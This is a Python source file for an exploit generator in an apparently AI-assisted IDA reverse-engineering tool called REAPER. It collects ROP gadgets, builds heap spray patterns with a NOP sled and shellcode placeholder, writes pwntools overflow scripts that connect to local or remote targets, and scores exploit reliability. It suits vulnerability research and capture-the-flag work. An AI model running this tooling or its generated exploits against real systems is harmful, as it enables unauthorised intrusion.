"""
hunter.py — ExploitGenerator for IDA-AI (REAPER)

Given a vulnerability dict (type, address, description, size_overwrite),
this class queries the IDA server for gadgets and produces:
  - ROP chain skeletons
  - Heap spray patterns
  - Full pwntools exploit scripts
  - Reliability estimates
  - Test harnesses
"""

import json
import os


class ExploitGenerator:
    """Build exploit primitives from vulnerability data returned by the REAPER agent."""

    def __init__(self, vulnerability, ida_client):
        """
        Args:
            vulnerability (dict): {
                type: str,         # "stack_overflow", "heap_uaf", "format_string", etc.
                address: int|str,  # EA of the vulnerable function
                description: str,  # Human-readable description
                size_overwrite: int, # How many bytes until RIP/EIP overwrite
                aslr: bool,        # Whether ASLR is enabled
            }
            ida_client: IDAClient instance (has .execute(payload) method)
        """
        self.vuln = vulnerability
        self.ida = ida_client

    # ──────────────────────────────────────────────────────────────
    #  ROP Chain Builder
    # ──────────────────────────────────────────────────────────────

    def generate_rop_chain(self, goal="shell"):
        """
        Build a ROP chain skeleton using gadgets discovered by IDA.

        Args:
            goal (str): "shell", "leak", "pivot"

        Returns:
            list[dict]: [{gadget, address}, ...]
        """
        try:
            result = self.ida.execute({"tool": "find_gadgets", "params": {}})
            gadgets = result.get("result", [])
            if isinstance(gadgets, str):
                # Error string
                return [{"error": gadgets}]

            chain = []
            useful_patterns = [
                "pop rdi", "pop rsi", "pop rdx", "pop rax",
                "pop rbx", "pop rcx", "pop r8", "pop r9",
                "ret", "syscall", "int 0x80",
                "pop esp", "pop ebp", "pop edi", "pop esi",
                "xchg rax, rsp", "leave",
            ]

            for g in gadgets:
                asm = g.get("asm", g.get("disasm", "")).lower().strip()
                for pat in useful_patterns:
                    if pat in asm:
                        chain.append({
                            "gadget":  g.get("asm", g.get("disasm", asm)),
                            "address": g.get("ea", g.get("address", 0)),
                        })
                        break

            # Sort by usefulness (pops before rets before syscalls)
            def _priority(entry):
                asm = entry["gadget"].lower()
                if "pop rdi" in asm: return 0
                if "pop rsi" in asm: return 1
                if "pop rdx" in asm: return 2
                if "pop rax" in asm: return 3
                if "syscall" in asm: return 10
                if "int 0x80" in asm: return 11
                if "ret" in asm and ";" not in asm: return 5
                return 20

            chain.sort(key=_priority)
            return chain

        except Exception as e:
            return [{"error": str(e)}]

    # ──────────────────────────────────────────────────────────────
    #  Heap Spray
    # ──────────────────────────────────────────────────────────────

    def generate_heap_spray(self, target_addr=0x0c0c0c0c):
        """
        Generate a heap spray pattern targeting `target_addr`.

        Returns:
            dict with pattern, target, spray_count, and a Python script snippet.
        """
        nop_sled = b"\x90" * 100
        shellcode_placeholder = b"\xcc" * 4  # INT3 breakpoints — replace with real shellcode
        chunk = nop_sled + shellcode_placeholder
        spray_count = 0x2000

        return {
            "pattern":      chunk[:16].hex() + "...",
            "target":       hex(target_addr),
            "spray_count":  spray_count,
            "chunk_size":   len(chunk),
            "script": (
                f"# Heap spray targeting {hex(target_addr)}\n"
                f"chunk = {repr(bytes(chunk))}\n"
                f"heap_spray = chunk * {spray_count}\n"
                f"# Send heap_spray before triggering the vulnerability\n"
            ),
        }

    # ──────────────────────────────────────────────────────────────
    #  pwntools Script Generator
    # ──────────────────────────────────────────────────────────────

    def generate_pwntools_script(self):
        """
        Generate a full pwntools exploit skeleton.

        Returns:
            str: Python source code
        """
        vuln_addr = self.vuln.get("address", 0)
        if isinstance(vuln_addr, int):
            addr_str = hex(vuln_addr)
        else:
            addr_str = str(vuln_addr)

        vuln_type   = self.vuln.get("type", "stack_overflow")
        size_over   = int(self.vuln.get("size_overwrite", 64))
        description = self.vuln.get("description", "")

        rop_chain = self.generate_rop_chain()

        # Format ROP gadgets as a Python comment block
        gadget_comment = "\n".join(
            f"# {hex(g.get('address', 0)) if isinstance(g.get('address'), int) else g.get('address', '?')}: {g.get('gadget', '')}"
            for g in rop_chain[:10]
        ) or "# No gadgets found — run find_gadgets manually in REAPER"

        reliability = self.estimate_reliability()

        script = f'''#!/usr/bin/env python3
"""
Auto-generated exploit skeleton by IDA-AI (REAPER)
Vulnerability : {vuln_type} @ {addr_str}
Description   : {description}
Est. reliability: {reliability:.0%}
"""

from pwn import *
import sys

context.arch     = 'amd64'
context.os       = 'linux'
context.log_level = 'debug'

# ─── Target Configuration ───
BINARY = './target'
LIBC   = './libc.so.6'  # Update path as needed

elf  = ELF(BINARY, checksec=True)
try:
    libc = ELF(LIBC)
except Exception:
    libc = None

# ─── ROP Gadgets (discovered by REAPER) ───
{gadget_comment}

# ─── Offset ───
PADDING = {size_over}   # Bytes to overwrite return address / saved regs

def exploit(target=None):
    if target:
        host, port = target.split(':')
        io = remote(host, int(port))
    elif len(sys.argv) > 2:
        io = remote(sys.argv[1], int(sys.argv[2]))
    else:
        io = process(BINARY)
        # Attach GDB for debugging:
        # gdb.attach(io, gdbscript="b *{addr_str}\\ncontinue")

    rop = ROP(elf)

    # ─── Build ROP chain ───
    # Example (uncomment + adjust):
    # rop.call('puts', [elf.got['puts']])   # Leak libc address
    # rop.call('main')                       # Return to main for second stage

    payload = flat([
        b'A' * PADDING,    # Overflow padding
        # rop.chain(),     # Uncomment once chain is built
    ])

    log.info(f"Payload: {{len(payload)}} bytes")

    # ─── Send Payload ───
    # Adjust the send trigger to match the actual vulnerable input vector:
    # io.sendlineafter(b'> ', payload)
    # io.send(payload)
    io.sendline(payload)

    io.interactive()


if __name__ == '__main__':
    exploit(sys.argv[1] if len(sys.argv) == 2 else None)
'''
        return script

    # ──────────────────────────────────────────────────────────────
    #  Reliability Estimator
    # ──────────────────────────────────────────────────────────────

    def estimate_reliability(self):
        """
        Estimate exploit reliability as a float in [0.0, 1.0].

        Heuristics:
        - Stack overflow is usually reliable
        - Heap corruption is noisy
        - ASLR reduces reliability unless we have a leak gadget
        - Use-after-free depends heavily on heap layout
        """
        score = 0.5  # neutral baseline
        vuln_type = self.vuln.get("type", "").lower()

        if "stack_overflow" in vuln_type or "stack overflow" in vuln_type:
            score += 0.3
        elif "format_string" in vuln_type or "format string" in vuln_type:
            score += 0.2
        elif "integer_overflow" in vuln_type or "integer overflow" in vuln_type:
            score += 0.1
        elif "heap" in vuln_type:
            score -= 0.2

        # ASLR penalty
        if self.vuln.get("aslr", True):
            score -= 0.2

        # NX (no-execute) penalty — need ROP
        if self.vuln.get("nx", True):
            score -= 0.05  # Minor: ROP handles this

        # PIE penalty — need info leak
        if self.vuln.get("pie", False):
            score -= 0.15

        # Stack canary penalty — need canary bypass
        if self.vuln.get("canary", False):
            score -= 0.2

        return self.reliability_report().get("score", max(0.0, min(1.0, score)))

    def reliability_report(self):
        """Return a scored reliability breakdown with blockers and suggestions."""
        score = 0.5
        factors = [{"name": "baseline", "delta": 0.5, "reason": "neutral starting confidence"}]
        blockers = []
        suggestions = []
        vuln_type = self.vuln.get("type", "").lower()

        if "stack_overflow" in vuln_type or "stack overflow" in vuln_type:
            score += 0.3
            factors.append({"name": "stack_overflow", "delta": 0.3, "reason": "direct overwrite primitives are usually repeatable"})
        elif "format_string" in vuln_type or "format string" in vuln_type:
            score += 0.2
            factors.append({"name": "format_string", "delta": 0.2, "reason": "format strings often provide leak/write primitives"})
        elif "integer_overflow" in vuln_type or "integer overflow" in vuln_type:
            score += 0.1
            factors.append({"name": "integer_overflow", "delta": 0.1, "reason": "integer bugs need layout validation"})
        elif "heap" in vuln_type:
            score -= 0.2
            factors.append({"name": "heap_layout", "delta": -0.2, "reason": "heap exploitation is allocator/layout sensitive"})
            suggestions.append("Add heap grooming and repeated-run stability checks.")

        if self.vuln.get("aslr", True):
            score -= 0.2
            factors.append({"name": "aslr", "delta": -0.2, "reason": "address randomization requires an information leak"})
            blockers.append("Missing leak/bypass for ASLR")

        if self.vuln.get("nx", True):
            score -= 0.05
            factors.append({"name": "nx", "delta": -0.05, "reason": "NX requires ROP/JOP or ret2libc"})
            suggestions.append("Verify a full ROP chain or ret2libc path.")

        if self.vuln.get("pie", False):
            score -= 0.15
            factors.append({"name": "pie", "delta": -0.15, "reason": "PIE randomizes code addresses"})
            blockers.append("Missing binary base leak for PIE")

        if self.vuln.get("canary", False):
            score -= 0.2
            factors.append({"name": "canary", "delta": -0.2, "reason": "stack canaries block simple return overwrite"})
            blockers.append("Missing canary leak or non-return-control path")

        if self.vuln.get("has_leak", False):
            score += 0.2
            factors.append({"name": "info_leak", "delta": 0.2, "reason": "leak primitive can defeat ASLR/PIE"})
            blockers = [b for b in blockers if "ASLR" not in b and "PIE" not in b]

        if self.vuln.get("controlled_ip", False):
            score += 0.15
            factors.append({"name": "controlled_ip", "delta": 0.15, "reason": "instruction pointer control is confirmed"})
        else:
            suggestions.append("Confirm instruction pointer control with a cyclic pattern.")

        if int(self.vuln.get("crash_repro_rate", 0) or 0) > 0:
            repro = min(int(self.vuln.get("crash_repro_rate", 0)), 100)
            delta = (repro - 50) / 250.0
            score += delta
            factors.append({"name": "crash_repro_rate", "delta": round(delta, 3), "reason": f"{repro}% observed crash reproducibility"})

        score = max(0.0, min(1.0, score))
        return {
            "score": score,
            "percentage": int(round(score * 100)),
            "rating": "high" if score >= 0.75 else ("medium" if score >= 0.45 else "low"),
            "factors": factors,
            "blockers": blockers,
            "suggestions": suggestions,
        }

    # ──────────────────────────────────────────────────────────────
    #  Test Harness
    # ──────────────────────────────────────────────────────────────

    def generate_test_harness(self):
        """
        Generate a bash test harness to run the exploit and validate success.

        Returns:
            str: Bash script
        """
        vuln_addr = self.vuln.get("address", 0)
        addr_str = hex(vuln_addr) if isinstance(vuln_addr, int) else str(vuln_addr)
        runs = int(self.vuln.get("harness_runs", 5) or 5)
        timeout_seconds = int(self.vuln.get("harness_timeout", 30) or 30)
        success_probe = self.vuln.get("success_probe", "")

        return f"""#!/bin/bash
# Auto-generated test harness by IDA-AI (REAPER)
# Vulnerability: {self.vuln.get('type', 'unknown')} @ {addr_str}

set -u

EXPLOIT="exploit.py"
BINARY="./target"
RUNS={runs}
TIMEOUT={timeout_seconds}
SUCCESS_PROBE={json.dumps(success_probe)}

echo "[*] Checking binary..."
[ -f "$BINARY" ] || {{ echo "ERROR: $BINARY not found"; exit 1; }}

pass=0
fail=0
mkdir -p harness_logs

echo "[*] Running exploit $RUNS time(s)..."
for i in $(seq 1 "$RUNS"); do
    log="harness_logs/run_$i.log"
    if timeout "$TIMEOUT" python3 "$EXPLOIT" >"$log" 2>&1; then
        if [ -n "$SUCCESS_PROBE" ] && ! grep -q "$SUCCESS_PROBE" "$log"; then
            echo "[-] Run $i completed but success probe was not found"
            fail=$((fail + 1))
        else
            echo "[+] Run $i passed"
            pass=$((pass + 1))
        fi
    else
        echo "[-] Run $i failed"
        fail=$((fail + 1))
    fi
done

echo "[*] Passed: $pass / $RUNS"
if [ "$pass" -gt 0 ]; then
    exit 0
else
    exit 1
fi
"""

    # ──────────────────────────────────────────────────────────────
    #  All-in-One Output
    # ──────────────────────────────────────────────────────────────

    def generate_all(self, output_dir="."):
        """
        Generate all exploit artifacts and write them to output_dir.

        Returns:
            dict: paths to generated files
        """
        os.makedirs(output_dir, exist_ok=True)
        paths = {}

        # pwntools script
        script = self.generate_pwntools_script()
        script_path = os.path.join(output_dir, "exploit.py")
        with open(script_path, "w", encoding="utf-8") as fh:
            fh.write(script)
        paths["exploit"] = script_path

        # Test harness
        harness = self.generate_test_harness()
        harness_path = os.path.join(output_dir, "run_exploit.sh")
        with open(harness_path, "w", encoding="utf-8") as fh:
            fh.write(harness)
        paths["harness"] = harness_path

        # Heap spray snippet
        spray = self.generate_heap_spray()
        spray_path = os.path.join(output_dir, "heap_spray.py")
        with open(spray_path, "w", encoding="utf-8") as fh:
            fh.write(f"# Heap spray generated by IDA-AI\n{spray['script']}\n")
        paths["heap_spray"] = spray_path

        # Metadata
        meta = {
            "vulnerability": self.vuln,
            "reliability":   self.estimate_reliability(),
            "reliability_report": self.reliability_report(),
            "rop_chain":     self.generate_rop_chain(),
        }
        meta_path = os.path.join(output_dir, "exploit_meta.json")
        with open(meta_path, "w", encoding="utf-8") as fh:
            json.dump(meta, fh, indent=2, default=str)
        paths["meta"] = meta_path

        return paths
